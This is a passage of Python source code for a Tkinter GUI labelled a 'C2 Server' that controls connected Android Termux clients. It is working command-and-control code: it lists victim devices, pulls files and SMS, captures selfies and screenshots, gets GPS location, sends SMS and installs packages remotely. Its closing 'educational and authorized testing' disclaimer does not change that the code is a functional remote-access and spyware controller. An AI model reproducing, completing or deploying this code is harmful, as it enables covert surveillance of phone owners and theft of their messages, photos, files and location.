            if filename not in ['.', '..']:
                save_path = filedialog.asksaveasfilename(initialfile=filename)
                if save_path:
                    self.send_command(self.current_client_id, f"download {filename}", wait_response=False)
                    self.log_message(f"Downloading: {filename}", "info")
    
    def cd_selected(self):
        """Change directory to selected"""
        if not self.current_client_id:
            self.log_message("No client selected", "warning")
            return
        
        selection = self.file_listbox.curselection()
        if not selection:
            return
        
        line = self.file_listbox.get(selection[0])
        parts = line.split()
        if parts:
            dirname = parts[-1]
            if dirname not in ['.', '..']:
                self.send_command(self.current_client_id, f"cd {dirname}", wait_response=False)
                self.refresh_files()
    
    def upload_file(self):
        """Upload file to device"""
        if not self.current_client_id:
            self.log_message("No client selected", "warning")
            return
        
        filepath = filedialog.askopenfilename()
        if filepath:
            with open(filepath, "rb") as f:
                data = base64.b64encode(f.read()).decode('utf-8')
            filename = os.path.basename(filepath)
            self.send_command(self.current_client_id, f"upload {filename} {data}", wait_response=False)
            self.log_message(f"Uploading: {filename}", "info")
    
    # ================== UI UPDATE FUNCTIONS ==================
    
    def process_queue(self):
        """Process message queue for UI updates"""
        while self.server_running:
            try:
                msg_type, client_id, data = self.message_queue.get(timeout=0.1)
                
                if msg_type == "add_client":
                    self.add_client_to_list(client_id, data)
                elif msg_type == "remove_client":
                    self.remove_client_from_list(client_id)
                elif msg_type == "response":
                    self.handle_response(client_id, data)
                elif msg_type == "image":
                    self.handle_image(client_id, data)
                elif msg_type == "file_data":
                    self.handle_file_data(client_id, data)
                elif msg_type == "battery_update":
                    self.update_battery_display(client_id, data)
                    
            except queue.Empty:
                pass
            except Exception:
                pass
    
    def add_client_to_list(self, client_id, device_info):
        """Add client to listbox"""
        device = device_info.get('device_model', 'Unknown')
        android = device_info.get('android_version', '')
        display = f"[{client_id}] {device[:20]} | Android {android}"
        
        self.client_listbox.insert(tk.END, display)
        self.client_listbox.itemconfig(tk.END, fg=COLORS['online'])
        
        self.client_count_label.config(text=f"Clients: {len(self.clients)}")
        
        # Auto-select first client
        if self.current_client_id is None:
            self.client_listbox.selection_set(0)
            self.on_client_select()
    
    def remove_client_from_list(self, client_id):
        """Remove client from listbox"""
        for i in range(self.client_listbox.size()):
            if self.client_listbox.get(i).startswith(f"[{client_id}]"):
                self.client_listbox.delete(i)
                if self.current_client_id == client_id:
                    self.current_client_id = None
                    self.client_info_label.config(text="No Device Selected")
                    self.client_battery_label.config(text="")
                    self.client_status_label.config(text="⚫ OFFLINE", fg=COLORS['offline'])
                break
        
        self.client_count_label.config(text=f"Clients: {len(self.clients)}")
    
    def on_client_select(self, event=None):
        """Handle client selection"""
        selection = self.client_listbox.curselection()
        if not selection:
            return
        
        display = self.client_listbox.get(selection[0])
        client_id = int(display.split("]")[0][1:])
        
        if client_id in self.clients:
            self.current_client_id = client_id
            client = self.clients[client_id]
            info = client["info"]
            
            device = info.get('device_model', 'Unknown')
            android = info.get('android_version', '')
            session = info.get('session_id', '')[:8]
            
            self.client_info_label.config(text=f"[{client_id}] {device} | Android {android}")
            self.client_status_label.config(text="🟢 ONLINE", fg=COLORS['online'])
            
            # Get battery info
            self.send_command(client_id, "termux-battery-status", wait_response=False)
            
            # Update device info tab
            self.device_info_text.delete("1.0", tk.END)
            self.device_info_text.insert(tk.END, json.dumps(info, indent=2))
            
            self.log_message(f"Selected client: {device} (ID: {client_id})", "info")
            
            # Refresh file list
            self.refresh_files()
    
    def handle_response(self, client_id, response):
        """Handle command response"""
        if client_id in self.response_queues:
            try:
                self.response_queues[client_id].put_nowait(response)
            except:
                pass
        
        if client_id == self.current_client_id:
            self.append_terminal(response, "output")
    
    def handle_image(self, client_id, data):
        """Handle image data (selfie/screenshot)"""
        try:
            if data.startswith("CAM_IMAGE:"):
                img_type = "selfie"
                data = data[10:]
            else:
                img_type = "screenshot"
                data = data[11:]
            
            img_data = base64.b64decode(data)
            timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
            filename = f"{img_type}_{client_id}_{timestamp}.jpg"
            
            with open(filename, "wb") as f:
                f.write(img_data)
            
            self.log_message(f"📸 {img_type.upper()} saved: {filename}", "success")
            
            if client_id == self.current_client_id:
                self.camera_output.insert(tk.END, f"[{datetime.now().strftime('%H:%M:%S')}] {img_type.upper()} saved: {filename}\n")
                self.camera_output.see(tk.END)
                
        except Exception as e:
            self.log_message(f"Image error: {e}", "error")
    
    def handle_file_data(self, client_id, data):
        """Handle downloaded file"""
        try:
            if data.startswith("FILE_DATA:"):
                parts = data.split(":", 2)
                if len(parts) >= 3:
                    filename = parts[1]
                    file_data = parts[2]
                else:
                    return
            else:
                return
            
            file_bytes = base64.b64decode(file_data)
            save_path = filedialog.asksaveasfilename(initialfile=os.path.basename(filename))
            
            if save_path:
                with open(save_path, "wb") as f:
                    f.write(file_bytes)
                self.log_message(f"Downloaded: {save_path} ({len(file_bytes):,} bytes)", "success")
                
        except Exception as e:
            self.log_message(f"Download error: {e}", "error")
    
    def update_battery_display(self, client_id, battery_info):
        """Update battery display for client"""
        if client_id == self.current_client_id:
            self.client_battery_label.config(text=f"🔋 {battery_info}")
    
    # ================== UTILITY FUNCTIONS ==================
    
    def log_message(self, message, level="info"):
        """Log message to status bar and console"""
        timestamp = datetime.now().strftime("%H:%M:%S")
        
        colors = {
            "success": COLORS['online'],
            "error": COLORS['offline'],
            "warning": "#dcdcaa",
            "info": COLORS['text_secondary']
        }
        
        self.status_bar.config(text=f"[{timestamp}] {message}", fg=colors.get(level, COLORS['text_secondary']))
        self.append_terminal(f"[{level.upper()}] {message}", "output")
    
    def clear_console(self):
        """Clear terminal output"""
        self.terminal_output.config(state=tk.NORMAL)
        self.terminal_output.delete("1.0", tk.END)
        self.terminal_output.config(state=tk.DISABLED)
    
    def save_logs(self):
        """Save logs to file"""
        filepath = filedialog.asksaveasfilename(defaultextension=".log", initialfile=f"c2_logs_{datetime.now().strftime('%Y%m%d')}.log")
        if filepath:
            with open(filepath, "w") as f:
                f.write(self.terminal_output.get("1.0", tk.END))
            self.log_message(f"Logs saved to {filepath}", "success")
    
    def open_logs_folder(self):
        """Open logs folder"""
        os.makedirs("c2_logs", exist_ok=True)
        os.startfile("c2_logs") if os.name == "nt" else os.system("open c2_logs" if sys.platform == "darwin" else "xdg-open c2_logs")
    
    def show_commands(self):
        """Show commands reference"""
        commands_text = """
=== C2 SERVER COMMANDS REFERENCE ===

TERMINAL COMMANDS:
  info                    - Get device info
  termux-battery-status  - Get battery status
  camselfie              - Take photo from camera
  screenshot             - Take screenshot
  location               - Get GPS location
  termux-sms-list        - List SMS messages
  pkg install <name>     - Install package
  pkg update             - Update packages
  ls, cd, pwd, cat       - File operations
  download <file>        - Download file
  sms <number> <text>    - Send SMS
  notify <title> <msg>   - Send notification
  toast <msg>            - Show toast
  vibrate [ms]           - Vibrate device

QUICK BUTTONS:
  Terminal tab - Quick command buttons
  PKG Manager - Install/remove packages
  SMS Control - Send/receive SMS
  Device Ctrl - Battery, location, contacts
  File Manager - Browse, upload, download
  Camera - Take selfie
"""
        messagebox.showinfo("Commands Reference", commands_text)
    
    def show_about(self):
        """Show about dialog"""
        about_text = """
C2 SERVER - Command & Control Center v2.0
=========================================

Professional C2 Server for Termux Client Management

Features:
- Multiple device management
- Real-time status monitoring
- Full Termux command control
- Package manager integration
- SMS control
- File transfer
- Camera capture
- Screenshot capture
- GPS location

Created for educational and authorized testing purposes only.
"""
        messagebox.showinfo("About", about_text)
    
    def on_closing(self):
        """Handle window closing"""
        if messagebox.askokcancel("Quit", "Do you want to quit C2 Server?"):
            self.server_running = False
            if self.server_socket:
                self.server_socket.close()
            self.root.destroy()
    
    def run(self):
        """Run the GUI"""
        self.root.mainloop()


# ================== MAIN ==================

if __name__ == "__main__":
    app = C2ServerGUI()
    app.run()